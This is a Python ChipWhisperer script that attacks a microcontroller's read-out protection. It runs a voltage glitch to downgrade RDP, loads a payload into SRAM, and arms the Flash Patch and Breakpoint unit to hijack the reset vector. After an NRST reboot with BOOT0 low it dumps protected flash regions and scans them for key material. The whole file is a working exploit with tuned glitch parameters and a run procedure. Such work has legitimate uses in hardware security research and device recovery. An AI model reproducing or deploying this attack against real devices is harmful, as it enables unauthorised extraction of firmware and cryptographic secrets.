#!/usr/bin/env python
"""fpb_jg_dump_nrst_boot0low.py - BOOT0-LOW variant of the NRST FPB flash-dump.

WHY THIS EXISTS (2026-11-28):
  Re-read of Joe Grand's F2 notebook (cells 25-29) + payload start.S nailed the bug
  in fpb_jg_dump_nrst.py: its final reboot holds BOOT0 *HIGH*, so the chip re-enters
  SRAM-boot context, where RDP1 BLOCKS flash reads. Its "flash faults -> needs
  glitch-2" note was a MISDIAGNOSIS: no RDP2 wall, just the wrong boot context.

  Grand's cell 29 sets BOOT0 *LOW* for the final NRST -> flash-boot application
  context, where RDP1 PERMITS flash reads, and the armed FPB (survives a pin reset;
  only POR clears it) remaps the flash reset vector into the SRAM _stage2 payload.
  No glitch-2 needed for the read.

TWO CHANGES vs fpb_jg_dump_nrst.py (everything else identical):
  1. nrst_reboot(): drive BOOT0 LOW (tio1=False) across the NRST pulse -> flash-boot.
  2. Step-3 FP_CTRL verify re-attach is OFF by default (VERIFY_FPB=1 to re-enable).
     Grand NEVER re-touches the debug port after arming; a re-attach/usbreset around
     a live FPB is suspect #1 for "stage2 silent on BOOT0-low". This isolates it.

OUTCOME DECODER after the BOOT0-low NRST:
  (a) stage2 greets      -> WIN. Flash reads IN-CONTEXT, no glitch-2. Dump proceeds.
  (b) silent, chip alive -> FPB-miss (suspect #2: alias vs absolute reset-vector
                            fetch / comparator). Salt-firmware booted instead.
  (c) fully dead         -> SP/stack fault in stage2's flash-boot entry.

Env: EXT_MIN(19200) EXT_MAX(19450) REPEAT(11) OFF_MS(200) MAXSHOTS(6000)
     VERIFY_FPB(0)  - 1 to re-attach SWD after stage1 and print FP_CTRL/RDP.
Run: /home/tdaly/.cwvenv/bin/python fpb_jg_dump_nrst_boot0low.py
"""
import os, sys, time, struct
import chipwhisperer as cw
import fpb_jg_dump as F
from fpb_jg_dump import (PAYLOAD, SRAM, FP_CTRL, NRST, REGIONS,
                         land_rdp1, swd_open, swd_release, rdp_of, sysreset,
                         ser_open, read_data)

HERE = os.path.dirname(os.path.abspath(__file__))
VERIFY_FPB = os.environ.get('VERIFY_FPB', '0') == '1'

def configure(scope):
    scope.clock.clkgen_freq = 100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try:
        scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=F.REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1=True; scope.io.tio2='high_z'; setattr(scope.io, NRST, 'high_z')
    scope.io.target_pwr=True; time.sleep(0.3)

def nrst_reboot_boot0low(scope):
    """CHANGE 1: BOOT0 LOW across the NRST pulse -> flash-boot context.
    No power cut: SRAM, transient RDP1 and the armed FPB all survive a pin reset."""
    scope.io.tio1=False                                  # BOOT0 LOW -> boot from FLASH
    time.sleep(0.02)
    setattr(scope.io, NRST, 'gpio_low'); time.sleep(0.05)
    setattr(scope.io, NRST, 'high_z');  time.sleep(0.3)

def main():
    payload=open(PAYLOAD,'rb').read()
    print(f'[+] payload {len(payload)}B  regions: '+', '.join(f'{n}@{a:#x}' for n,a,_ in REGIONS), flush=True)
    print(f'[+] VERIFY_FPB={"on" if VERIFY_FPB else "off (Grand-faithful: no re-attach)"}', flush=True)
    scope=cw.scope(); configure(scope)

    # (1) downgrade -> RDP1
    print('[.] (1) downgrade glitch -> RDP1 ...', flush=True)
    land_rdp1(scope)
    # (2) payload -> SRAM + verify
    for i in range(0,len(payload),4):
        F._dev.set_mem32(SRAM+i, struct.unpack('<I', payload[i:i+4].ljust(4,b'\0'))[0])
    rb=b''.join(struct.pack('<I', F._dev.get_mem32(SRAM+i)) for i in range(0,len(payload),4))[:len(payload)]
    print(f'[+] (2) payload loaded @0x20000000  verify={"OK" if rb==payload else "MISMATCH"}', flush=True)
    if rb!=payload: print('[!] payload verify failed'); return
    # (3) SYSRESETREQ (BOOT0 high) -> stage1 runs from SRAM, arms FPB.
    #     _dev is the SWD session land_rdp1 left open; sysreset() uses it directly.
    scope.io.tio1=True; time.sleep(0.01)
    sysreset(); time.sleep(0.1)
    if VERIFY_FPB:
        # CHANGE 2 (diagnostic mode): re-attach to confirm arm. Suspected to disturb FPB.
        swd_open(); time.sleep(0.1)
        fpc=F._dev.get_mem32(FP_CTRL); rdp=rdp_of()
        print(f'[+] (3) stage1 ran: FP_CTRL=0x{fpc:08x} (EN={fpc&1})  RDP=0x{rdp:02x}', flush=True)
        if not (fpc&1 and rdp==0xff):
            print('[!] FPB not armed / RDP lost - abort'); return
    else:
        print('[+] (3) stage1 fired via SYSRESETREQ; NOT re-attaching SWD (Grand-faithful).', flush=True)
    # (4) release debugger, (5) BOOT0-LOW NRST reboot -> flash-boot -> FPB -> stage2
    swd_release()
    print('[.] (5) NRST reboot, BOOT0 LOW (flash-boot), no power cut -> stage2 ...', flush=True)
    nrst_reboot_boot0low(scope)
    ser=ser_open(); greet=b''
    t0=time.time()
    while time.time()-t0 < 8:
        ser.reset_input_buffer(); ser.write(b'\x55'); ser.flush(); time.sleep(0.08)
        greet=ser.read(64)
        if b'stage 2' in greet: break
    print(f'[+] stage2 greeting: {greet!r}', flush=True)
    if b'stage 2' not in greet:
        print('[!] stage2 did NOT greet. Decode:', flush=True)
        print('    (b) if the salt-firmware is running normally -> FPB-MISS (alias/comparator).', flush=True)
        print('    (c) if the chip is fully dead -> SP/stack fault in stage2 flash-boot entry.', flush=True)
        print(f'    last bytes seen: {greet!r}', flush=True)
        scope.io.tio1=True
        return
    # (6) dump regions - should now SUCCEED in flash-boot context (no glitch-2)
    os.makedirs(os.path.join(HERE,'dumps'), exist_ok=True)
    for name,addr,length in REGIONS:
        try:
            data=read_data(ser,addr,length)
            if name=='uid':
                data=b''.join(reversed([data[i:i+4] for i in range(0,12,4)]))
            fp=os.path.join(HERE,'dumps',f'b0low_{name}_{addr:08x}.bin'); open(fp,'wb').write(data)
            nonff=sum(1 for b in data if b!=0xFF)
            mk=data.find(b'\x02\x00\x3c\x00')
            print(f'[+] {name} @0x{addr:08x} {length}B non-FF={nonff} -> {fp}'
                  + (f'  KEYMAT 02 00 3C 00 @+0x{mk:x}!' if mk>=0 else ''), flush=True)
        except Exception as e:
            print(f'[!] {name} @0x{addr:08x} failed: {e!r}', flush=True)
    scope.io.tio1=True
    print('[.] done. (BOOT0 restored high.)', flush=True)

if __name__=='__main__':
    main()
